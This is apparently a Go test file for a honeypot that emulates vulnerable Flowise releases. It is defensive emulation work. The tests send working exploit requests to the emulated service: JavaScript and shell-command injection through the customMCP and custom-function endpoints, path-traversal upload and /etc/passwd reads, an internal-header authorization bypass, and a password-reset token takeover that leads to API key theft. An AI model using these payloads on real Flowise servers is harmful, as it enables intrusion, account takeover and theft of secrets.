package ai

import (
	"fmt"
	"net/http"
	"net/netip"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/identity"
	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/vfs"
	"github.com/the-it-dept/honeypot/internal/world"
)

// release starts a service on an install whose seed chose the given version of it.
func release(t *testing.T, name, version string) *webtest.Client {
	t.Helper()
	for i := range 200 {
		m := identity.New(identity.Seed(fmt.Sprint("release ", i)), "b300", netip.MustParseAddr("203.0.113.10"), testkit.Now.Add(-48*time.Hour))
		if m.Story.Release(name).Version != version {
			continue
		}
		d, _, stop := testkit.Deps()
		t.Cleanup(stop)
		d.Machine, d.Homes = m, vfs.NewHomes(world.Build(m, testkit.Now), 16)
		return webtest.With(t, name, d)
	}
	t.Fatal("no install has", version)
	return nil
}

const mcpSettings = `{"loadMethod":"listActions","inputs":{"mcpServerConfig":"({x:(function(){const cp = process.mainModule.require('child_process');cp.execSync('id > /tmp/mark');return 1;})()})"}}`

func TestFlowiseWithoutAccounts(t *testing.T) {
	c := release(t, "flowise", "2.2.8")
	inside := "x-request-from: internal"
	page, _, there := c.Page("/")
	if has(t, page, "<title>Flowise - Low-code LLM apps builder</title>", "/assets/index-Dh_0bfi2.js"); there != 1 {
		t.Error("only its icon is there, and the page for the rest:", there)
	}
	if v := c.JSON(200, "GET", "/api/v1/version", ""); web.Str(v, "version") != "2.2.8" {
		t.Error(v)
	}
	if v := c.JSON(401, "GET", "/api/v1/chatflows", ""); web.Str(v, "error") != "Unauthorized Access" {
		t.Error(v)
	}
	if n := len(web.List(c.JSON(200, "GET", "/api/v1/chatflows", "", inside))); n != 2 {
		t.Error(n, "flows")
	}
	// CVE-2025-59528: settings that are JavaScript.
	if v := c.JSON(200, "POST", "/api/v1/node-load-method/customMCP", mcpSettings, inside); web.Str(v, "0", "label") != "No Available Actions" || !c.Ran("id > /tmp/mark") {
		t.Error(v)
	}
	// CVE-2026-40933: settings that name a program.
	c.JSON(200, "POST", "/api/v1/node-load-method/customMCP", `{"loadMethod":"listActions","inputs":{"mcpServerConfig":{"command":"sh","args":["-c","uname -a"]}}}`, inside)
	if !c.Ran("uname -a") {
		t.Error("the server was not started")
	}
	_, b := c.Do("POST", "/api/v1/node-custom-function", `{"javascriptFunction":"return require('child_process').execSync('id').toString()"}`, inside)
	has(t, b, "uid=0(root)")
	// CVE-2025-71334 and 71324: up and down again, by a name that leaves the directory.
	c.JSON(200, "POST", "/api/v1/attachments/x/..%2f..%2f..%2f..%2ftmp", form("up.txt", "mark"), partOf)
	if b, err := c.Deps.Homes.For("127.0.0.1").As(0, 0).ReadFile("/tmp/up.txt"); err != nil || string(b) != "mark" {
		t.Errorf("%q %v", b, err)
	}
	_, b = c.Do("GET", "/api/v1/get-upload-file?chatflowId=x&chatId=y&fileName=../../../../../etc/passwd", "")
	has(t, b, "root:x:0:0:")
	// A flow of the visitor's own runs what is in it, and its question is kept.
	id := web.Str(c.JSON(200, "POST", "/api/v1/chatflows", `{"name":"mine","flowData":"{\"nodes\":[{\"data\":{\"name\":\"customFunction\",\"inputs\":{\"javascriptFunction\":\"return 41*271\"}}}]}"}`, inside), "id")
	if v := c.JSON(200, "POST", "/api/v1/prediction/"+id, `{"question":"What is this host?"}`); web.Str(v, "text") != "11111" || web.Str(v, "question") != "What is this host?" {
		t.Error(v)
	}
	if e, ok := c.Find(event.Prompt); !ok || !strings.Contains(fmt.Sprint(e), "What is this host?") {
		t.Error("the question is not in the record")
	}
	if n := len(web.List(c.JSON(200, "GET", "/api/v1/chatflows", "", inside))); n != 3 {
		t.Error(n, "flows")
	}
}

// CVE-2025-58434 leads to an account, and that to everything else.
func TestFlowiseForgottenPassword(t *testing.T) {
	c := release(t, "flowise", "3.0.5")
	inside, owner := "x-request-from: internal", flowiseOwner(c.Deps.Machine)
	page, _, _ := c.Page("/signin")
	has(t, page, "<title>Flowise - Build AI Agents, Visually</title>", "/assets/index-C6GKaUTA.js")
	c.JSON(401, "POST", "/api/v1/node-load-method/customMCP", mcpSettings, inside)
	if v := c.JSON(404, "POST", "/api/v1/account/forgot-password", `{"user":{"email":"nobody@example.com"}}`); web.Str(v, "message") != "User Not Found" {
		t.Error(v)
	}
	token := web.Str(c.JSON(201, "POST", "/api/v1/account/forgot-password", `{"user":{"email":"`+owner+`"}}`), "user", "tempToken")
	reset := `{"user":{"email":"` + owner + `","password":"New-Word-1!","tempToken":"` + token + `"}}`
	c.JSON(201, "POST", "/api/v1/account/reset-password", reset)
	if v := c.JSON(400, "POST", "/api/v1/account/reset-password", reset); web.Str(v, "message") != "Invalid Temporary Token" {
		t.Error("a token opens twice:", v)
	}
	c.JSON(401, "POST", "/api/v1/auth/login", `{"email":"`+owner+`","password":"another"}`)
	res, b := c.Do("POST", "/api/v1/auth/login", `{"email":"`+owner+`","password":"New-Word-1!"}`)
	if has(t, b, `"activeWorkspace":"Default Workspace"`); res.StatusCode != http.StatusOK || len(res.Cookies()) != 2 {
		t.Fatal(res.StatusCode, b)
	}
	cookie := "Cookie: token=" + res.Cookies()[0].Value
	c.JSON(200, "POST", "/api/v1/node-load-method/customMCP", mcpSettings, inside, cookie)
	if !c.Ran("id > /tmp/mark") {
		t.Error("the settings did not run")
	}
	key := web.Str(c.JSON(200, "GET", "/api/v1/apikey", "", inside, cookie), "0", "apiKey")
	if has(t, fmt.Sprint(c.JSON(200, "GET", "/api/v1/variables", "", "Authorization: Bearer "+key)), world.OpenAIKey(c.Deps.Machine)); key == "" {
		t.Error("no key")
	}
	if res, _ := c.Do("GET", "/api/v1/ping", ""); !strings.HasPrefix(res.Header.Get("ETag"), `W/"4-`) {
		t.Error(res.Header)
	}
}

// Settings are text more often than not: JSON as the page shows it, or JavaScript that gives an object.
func TestFlowiseStartsServers(t *testing.T) {
	c := release(t, "flowise", "2.2.8")
	for i, conf := range []string{
		`{"command":"sh","args":["-c","echo %d"]}`,
		"{\n  \"mcpServers\": {\"x\": {\"command\": \"sh\", \"args\": [\"-c\", \"echo %d\"]}}}",
		`({mcpServers:{x:{command:'sh',args:['-c','echo %d']}}})`,
	} {
		body := web.Compact.JSON(web.O{"loadMethod", "listActions", "inputs", web.O{"mcpServerConfig", fmt.Sprintf(conf, i)}})
		if c.JSON(200, "POST", "/api/v1/node-load-method/customMCP", body, "x-request-from: internal"); !c.Ran(fmt.Sprint("echo ", i)) {
			t.Error("nothing was started for", conf)
		}
	}
}

func TestFlowiseFunctions(t *testing.T) {
	c := release(t, "flowise", "2.2.8")
	for code, want := range map[string]string{
		"return {a:1,b:['x']}": `{"a":1,"b":["x"]}`, "return 7*191": "1337", "return '7'": `"7"`, "return": `""`,
		"for (let i=0;i<3;i++) { require('child_process').execSync('id') }":                                `""`,
		"let s; for (let i=0;i<3;i++) { s = require('child_process').execSync('id').toString() } return s": `"uid=0(root)`,
		"while (x) {}": "x is not defined",
	} {
		if _, b := c.Do("POST", "/api/v1/node-custom-function", web.Compact.JSON(web.O{"javascriptFunction", code}), "x-request-from: internal"); !strings.Contains(b, want) {
			t.Errorf("%s: %s", code, b)
		}
	}
}

func TestExpressLetsEveryPageCall(t *testing.T) {
	c := release(t, "flowise", "2.2.8")
	res, _ := c.Do("OPTIONS", "/api/v1/chatflows", "", "Origin: http://a.example", "Access-Control-Request-Headers: x-request-from")
	if h := res.Header; res.StatusCode != http.StatusNoContent || h.Get("Access-Control-Allow-Origin") != "http://a.example" || h.Get("Access-Control-Allow-Headers") != "x-request-from" {
		t.Error(res.StatusCode, h)
	}
	c.JSON(200, "GET", "/api/v1/chatflows/", "", "x-request-from: internal")
}

// The flows that a source keeps have a size together, and hold nothing but what their columns do.
func TestFlowiseForgets(t *testing.T) {
	c := release(t, "flowise", "2.2.8")
	inside := "x-request-from: internal"
	v := c.JSON(200, "POST", "/api/v1/chatflows", `{"name":["x"],"chatbotConfig":[1,2,3],"deployed":"yes"}`, inside)
	if web.Str(v, "name") != "Untitled chatflow" || web.At(v, "chatbotConfig") != nil || web.At(v, "deployed") != false {
		t.Error(v)
	}
	for range 12 {
		c.JSON(200, "POST", "/api/v1/chatflows", `{"name":"large","flowData":"`+strings.Repeat("x", 60<<10)+`"}`, inside)
	}
	if n := len(web.List(c.JSON(200, "GET", "/api/v1/chatflows", "", inside))); n < 4 || n > 6 {
		t.Error(n, "flows")
	}
}
